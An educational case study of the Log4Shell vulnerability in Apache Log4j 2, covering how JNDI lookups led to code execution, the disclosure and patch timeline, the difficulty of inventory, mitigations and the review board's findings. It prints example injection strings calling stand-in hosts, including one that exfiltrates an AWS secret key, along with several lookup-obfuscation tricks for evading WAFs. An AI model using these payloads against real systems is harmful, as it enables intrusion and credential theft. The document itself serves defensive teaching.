---
title: "Case study: Log4Shell, the logging bug that broke the internet's December"
date: 2026-12-28
summary: A case study of CVE-2021-44228 (Log4Shell), the remote code execution flaw in Apache Log4j 2 disclosed in December 2021. Covers how message lookups and JNDI turned a log line into code execution, the timeline from Alibaba's report to four patched releases, exploitation in the wild and WAF evasion, why finding every copy was the hardest part, the follow-up CVEs, the US Cyber Safety Review Board's findings (an "endemic" vulnerability, 33,000 hours at one department), and lessons for logging, dependencies, egress control, SBOMs and open source maintenance.
tags: case study, security
daily: true
---

On 9 December 2021, a proof of concept appeared publicly for a flaw in Apache Log4j 2, the most widely used logging library in the Java ecosystem. If an attacker could get a string like `${jndi:ldap://attacker.example/a}` into anything a vulnerable application logged (a User-Agent header, a username, a chat message in Minecraft), Log4j would reach out to the attacker's server and could end up running the attacker's code. The flaw, CVE-2021-44228, nicknamed **Log4Shell**, got the maximum CVSS score of 10.0. Within days, attackers were scanning the whole internet; Cloudflare was blocking tens of thousands of exploit attempts per minute. For defenders, the hard part wasn't the patch, which was small. It was finding every place Log4j was running: deep in dependency trees, inside fat JARs, in vendor appliances and in forgotten services. The US Cyber Safety Review Board later called it an "endemic vulnerability" that will remain in systems for years. This case study explains how the bug worked, how the response unfolded, and what it teaches about building and operating software.

## 1. Background: Log4j and lookups

Log4j 2 is an Apache Software Foundation project, a rewrite of the original Log4j, used directly or indirectly by an enormous number of Java applications, frameworks and products: web apps, Elasticsearch, Kafka tooling, Minecraft servers, enterprise software and network appliances. Like most logging libraries, it formats messages with parameters: `log.info("User-Agent: {}", userAgent)`.

Log4j 2 also supports **lookups**, a template syntax `${prefix:name}` that is replaced with a value when the message is processed. `${java:version}` inserts the Java version; `${env:HOME}` inserts an environment variable; `${date:...}` a formatted date. Lookups are useful in configuration files, for example to put a hostname in a log file path.

The crucial detail: Log4j evaluated lookups not only in configuration but **inside the formatted log message itself**, including the parts that came from parameters. So if `userAgent` contained `${java:version}`, the log line would show the Java version. The application developer never asked for template evaluation of user input; it happened inside the library.

In 2013, version 2.0-beta9 added a **JNDI lookup** (ticket LOG4J2-313), as John Graham-Cumming's Cloudflare explainer notes. JNDI (Java Naming and Directory Interface) is a Java API for looking up objects from naming and directory services such as LDAP, RMI and DNS. `${jndi:ldap://example.com/a}` tells Log4j to query that LDAP server and use the object it returns.

## 2. From a log line to code execution

Put those together and you get the attack chain:

<!--diagram:log4shell-chain-1228-->

1. **The attacker sends input** containing a lookup, for example in an HTTP header: `User-Agent: ${jndi:ldap://evil.example/a}`. Any field that might be logged works: usernames, search terms, form fields, chat messages, device names.
2. **The application logs it**, perhaps on a different service, hours later, deep in a pipeline that processes the data.
3. **Log4j evaluates the lookup** in the message and makes a JNDI request: an outbound LDAP connection from the server to the attacker's host.
4. **The attacker's LDAP server responds** with a JNDI reference pointing to a Java class hosted on an attacker-controlled web server, or with a serialized Java object.
5. **The JVM loads and executes it**, or deserializes the object, which can trigger code through "gadget" classes on the application's classpath. The attacker now runs code with the application's privileges.

Even where step 5 was blocked, step 3 alone leaked information: an attacker could use `${jndi:ldap://evil.example/${env:AWS_SECRET_ACCESS_KEY}}` to exfiltrate environment variables in the lookup's hostname or path, or simply use a DNS lookup to confirm a target was vulnerable.

Three properties made this unusually bad:

- **Trivial to exploit.** One string, no authentication, no memory corruption, no knowledge of the target.
- **Huge reach.** The vulnerable input could travel through queues and databases and be logged by a completely different, internal system, so perimeter scanning didn't show the real exposure.
- **Ubiquity.** Log4j was a transitive dependency of a large share of Java software, often without the application team knowing.

## 3. Timeline

The Cyber Safety Review Board's report and Apache's security page give the key dates:

- **24 November 2021:** a security engineer from the Alibaba Cloud Security team reports the issue to the Apache Log4j team by email.
- **1 December onwards:** Cloudflare later reported seeing exploit attempts in its logs on 1 December, more than a week before public disclosure, so someone was already using the technique.
- **5-6 December:** a fix is committed and tagged as a release candidate.
- **9 December:** the issue becomes public, including a proof of concept. Cloudflare saw the first exploitation attempt after public disclosure nine minutes later.
- **10 December:** Log4j **2.15.0** is published and the CVE becomes public. 2.15.0 disables message lookups by default.
- **13-14 December:** a second issue, **CVE-2021-45046**, shows the 2.15.0 fix was incomplete in some non-default configurations (context lookups in pattern layouts such as `$${ctx:loginId}`). Initially rated moderate (3.7), it was raised to **critical (9.0)** when remote code execution was shown possible. **2.16.0** removes message lookups entirely and disables JNDI by default.
- **17-18 December:** **CVE-2021-45105**, a denial of service via unbounded recursion in lookups (CVSS 5.9), fixed in **2.17.0**.
- **28 December:** **CVE-2021-44832**, remote code execution through the JDBC Appender for an attacker who can modify logging configuration (CVSS 6.6), fixed in **2.17.1**. Backports covered Java 7 (2.12.x) and Java 6 (2.3.x).

So in under three weeks, teams that had patched to 2.15.0 had to patch again to 2.16.0, again to 2.17.0 and again to 2.17.1. Every round meant rebuilding and redeploying every affected service, and waiting on every vendor.

## 4. Exploitation and evasion

Attackers moved fast. Cloudflare's 14 December analysis shows the mean number of blocked exploit requests per minute across its network rising from about 5,500 on 10 December to about 27,000 on 12 December. Payloads appeared in User-Agent, Referer and URL parameters, and attackers quickly sprayed them into any field that might be logged.

Web application firewall rules that blocked the literal string `${jndi:` were evaded within hours, because the lookup language itself could be used for obfuscation:

- `${lower:J}` evaluates to `j`, so `${${lower:j}ndi:...}` spells "jndi" without the literal string.
- `${env:NOTSET:-j}` returns the default value `j` when the variable doesn't exist.
- `${::-j}` uses an empty lookup with a default.
- Nesting allowed endless combinations: `${${::-j}${::-n}${::-d}${::-i}:...}`.

Cloudflare's advice was to treat any `${` in untrusted input as suspicious, and it sanitised its own logs by rewriting `${` to `x{`. The episode is a good illustration of why WAFs are a mitigation and not a fix: when the vulnerable component has its own expression language, attackers can use it to rewrite their payloads faster than you can write rules.

Observed payloads ranged from scanning and DNS callbacks to cryptocurrency miners, botnet malware, and later ransomware and state-linked intrusion attempts. Minecraft servers and clients were among the first widely exploited targets, because chat messages were logged.

## 5. The hardest part: finding it

The fix in code was small: upgrade one library, or delete one class. The response was enormous because organisations had to answer a deceptively simple question: **where are we running log4j-core 2.x?**

That was hard because:

- **Transitive dependencies.** Most applications didn't depend on Log4j directly; a framework or library did, sometimes several layers down.
- **Shaded and fat JARs.** Many applications bundle dependencies into one JAR, sometimes renaming packages ("shading"), so a filename search for `log4j-core-2.14.1.jar` misses them. Scanners had to look inside archives, recursively, and match class files.
- **Vendor products.** Appliances, commercial software and SaaS tools included Log4j, and customers could only wait for vendor advisories and patches. Lists of affected vendors ran to hundreds of entries.
- **Forgotten systems.** Old internal tools, test environments, build servers and container images no one had rebuilt in years.
- **Data paths.** Even after patching edge services, attacker strings stored in databases or queues could be logged later by an unpatched internal system.

The CSRB's report captures the cost: "one federal cabinet department reported dedicating **33,000 hours** to Log4j vulnerability response." Many organisations told the board they couldn't quickly determine where vulnerable code was. The board's headline finding is that Log4j is an **endemic vulnerability**: vulnerable instances will remain in systems for years, perhaps a decade or more. It also noted it was not aware of significant Log4j-based attacks on critical infrastructure systems, which it partly credited to the scale of the response.

## 6. Mitigations that worked (and didn't)

In order of effectiveness:

- **Upgrade Log4j** to a fixed version (ultimately 2.17.1 on Java 8, 2.12.4 on Java 7, 2.3.2 on Java 6). This is the real fix.
- **Remove the `JndiLookup` class** from the JAR (`zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class`), a widely recommended stopgap when you couldn't rebuild quickly, including inside vendor products where support allowed.
- **The `formatMsgNoLookups` flag** (`-Dlog4j2.formatMsgNoLookups=true` or an environment variable) for 2.10 and later was the first widely shared mitigation, but it didn't cover all code paths (the gap behind CVE-2021-45046) and didn't exist in older versions. Apache later withdrew it as a sufficient mitigation.
- **Egress filtering.** Servers that couldn't open outbound connections to arbitrary internet hosts on LDAP, RMI or other ports couldn't fetch the attacker's payload. Organisations with default-deny egress were far less exposed, even before patching. DNS-based data exfiltration still often worked, because DNS egress is rarely restricted.
- **Newer Java runtimes.** Since 2018-era Java 8 updates, JNDI no longer loads remote classes from LDAP references by default (`trustURLCodebase` defaults to false). That blocked the simplest path to step 5, but attackers could still use deserialization gadgets on the classpath, and information leakage via lookups still worked. It helped; it wasn't sufficient.
- **WAF rules.** Bought time and reduced noise, but were evaded quickly, as section 4 shows, and couldn't protect internal systems that logged data from other sources.

## 7. What the CSRB recommended

The Cyber Safety Review Board, created by a 2021 US executive order, made Log4j its first review, published in July 2022 after engaging with nearly 80 organisations and individuals. Its 19 recommendations fall into four groups:

1. **Address continued risks of Log4j**: keep finding and upgrading vulnerable instances, and be ready to keep doing so for years.
2. **Drive existing best practices**: asset and software inventories, vulnerability response programmes, documented processes for triage and patching, and coordinated disclosure.
3. **Build a better software ecosystem**: secure development training for developers, improving the security of open source projects, **software bills of materials (SBOMs)** so organisations know what components they run, and better tooling to use them.
4. **Investments in the future**: baseline requirements for software security, research on software transparency and security, and funding for critical open source.

The board also observed that Log4j, like much critical open source, was maintained by a small group of volunteers, and called for more resources for that community. It raised concerns about a Chinese regulation requiring vulnerabilities to be reported to the government, which could give early access to unpatched flaws.

## 8. Lessons for engineers

**Treat logging as an input-processing surface.** Logs feel passive, but a logger that interprets its input is a parser running on attacker-controlled data. Prefer structured logging (fields, not interpolated strings), encode untrusted values, and be suspicious of any library feature that evaluates templates or expressions on data. The same class of bug appears in template engines (server-side template injection), spreadsheet exports (CSV formula injection) and expression languages in frameworks.

**Know what you run.** The organisations that responded fastest could query an inventory: which services, images and hosts include `log4j-core` and at what version. That means SBOMs generated at build time (CycloneDX or SPDX), software composition analysis in CI, scanning of container registries and running hosts, and an asset inventory that includes vendor products. Build these before the next Log4Shell; you can't build them during it.

**Make rebuilding and redeploying cheap.** Four rounds of patches in three weeks were survivable for teams with automated builds, dependency update tooling and fast deploy pipelines, and miserable for teams that deploy quarterly or have services nobody can build any more. A service you can't rebuild is a service you can't patch.

**Default-deny egress.** Most servers have no reason to open connections to arbitrary internet hosts. Restricting egress to known destinations (through proxies or network policies) turns many remote-code-execution bugs into failed exploits, and makes callbacks visible in logs.

**Minimise features, minimise dependencies.** JNDI lookups in log messages were a feature very few users needed, enabled by default for eight years. Libraries should default to the smallest safe feature set, and applications should prefer smaller dependency trees where practical. Each dependency is code you run with your privileges.

**Defence in depth worked.** Newer Java defaults, egress filtering, WAFs and least-privilege runtimes each broke part of the chain for some organisations. None was sufficient, but each reduced impact while patching caught up.

**Support the maintainers you depend on.** Critical infrastructure rested on volunteers who spent their December shipping four releases under global pressure. Funding foundations, contributing engineers and security reviews, and participating in initiatives like OpenSSF are investments in your own supply chain.

**Plan for the long tail.** Vulnerable versions will keep appearing in old images, vendor appliances and acquired companies' systems. Keep detection rules and scanning in place long after the news cycle ends.

## Key takeaways

- Log4j 2 evaluated `${...}` lookups inside log messages, including user-supplied text. The JNDI lookup (added in 2.0-beta9, 2013) let a logged string make Log4j fetch and potentially execute attacker-controlled code: CVE-2021-44228, CVSS 10.0.
- Reported to Apache on 24 November 2021 by an Alibaba Cloud engineer, exploited from at least 1 December, public on 9-10 December; follow-up CVEs drove releases 2.15.0, 2.16.0, 2.17.0 and 2.17.1 within three weeks.
- Cloudflare saw blocked exploit attempts rise to about 27,000 per minute by 12 December; attackers used nested lookups like `${lower:j}` to evade WAF rules.
- The hardest part was inventory: transitive, shaded and vendor-bundled copies. One US cabinet department spent 33,000 hours on the response; the CSRB called Log4j "endemic."
- Effective mitigations were upgrading, removing `JndiLookup`, egress filtering and modern Java defaults; WAFs and the `formatMsgNoLookups` flag were partial.
- Lessons: treat logging as a parser of untrusted input, keep SBOMs and inventories, make rebuilds cheap, deny egress by default, minimise features and dependencies, and fund the open source you rely on.

## Discussion questions

1. If a Log4Shell-class vulnerability were announced in a popular library tomorrow, how long would it take you to list every service, image and vendor product that includes it? What would make that a query rather than a hunt?
2. Which of your production servers can open outbound connections to arbitrary internet hosts today? What would default-deny egress break, and how would you roll it out?
3. Where in your stack does a library interpret data as templates or expressions (loggers, template engines, query builders, spreadsheet exports)? Which of them could receive untrusted input?
4. Your team patched to 2.15.0 on day one. Three days later 2.16.0 ships, then 2.17.0. What in your build and deploy process would make the second and third rounds fast, or slow?
5. Which open source projects does your company depend on most heavily, and how many maintainers do they have? What would supporting them look like in practice?

## Sources

- Cyber Safety Review Board, "Review of the December 2021 Log4j Event", July 2022, and its key findings and recommendations summary. https://www.cisa.gov/sites/default/files/publications/CSRB-Report-on-Log4-July-11-2022_508.pdf
- Apache Logging Services, "Apache Log4j Security Vulnerabilities" (CVE details, affected and fixed versions). https://logging.apache.org/log4j/2.x/security.html
- John Graham-Cumming, "Inside the Log4j2 vulnerability (CVE-2021-44228)", Cloudflare Blog, 10 December 2021. https://blog.cloudflare.com/inside-the-log4j2-vulnerability-cve-2021-44228
- Cloudflare Blog, post on exploitation of CVE-2021-44228 before public disclosure and the evolution of WAF evasion patterns, 14 December 2021. https://blog.cloudflare.com/exploitation-of-cve-2021-44228-before-public-disclosure-and-evolution-of-waf-evasion-patterns
- Apache Software Foundation, "Apache Log4j CVEs" news post, December 2021.
- CISA Log4j vulnerability guidance and affected-vendor list (GitHub), December 2021 onwards.
- OpenSSF and CycloneDX/SPDX documentation on SBOMs.
- Earlier readings on this site: software supply chain security, secrets management, mTLS and workload identity, progressive delivery.

*Verification note: the report date and reporter's affiliation, fix commit dates, 33,000-hour figure, critical-infrastructure statement and "endemic" finding (CSRB report and summary); CVE severities, affected ranges and fixed versions (Apache security page); the lookup mechanism, LOG4J2-313 origin and JndiLookup removal command (Cloudflare explainer); and the pre-disclosure exploitation, request rates and evasion patterns (Cloudflare analysis) were checked today. The exact day-by-day dates of the 2.16.0, 2.17.0 and 2.17.1 releases, the formatMsgNoLookups history, Java's trustURLCodebase default change, observed payload types, Minecraft details and the CSRB's creation by executive order are from memory rather than re-checked today. The lessons are my synthesis.*
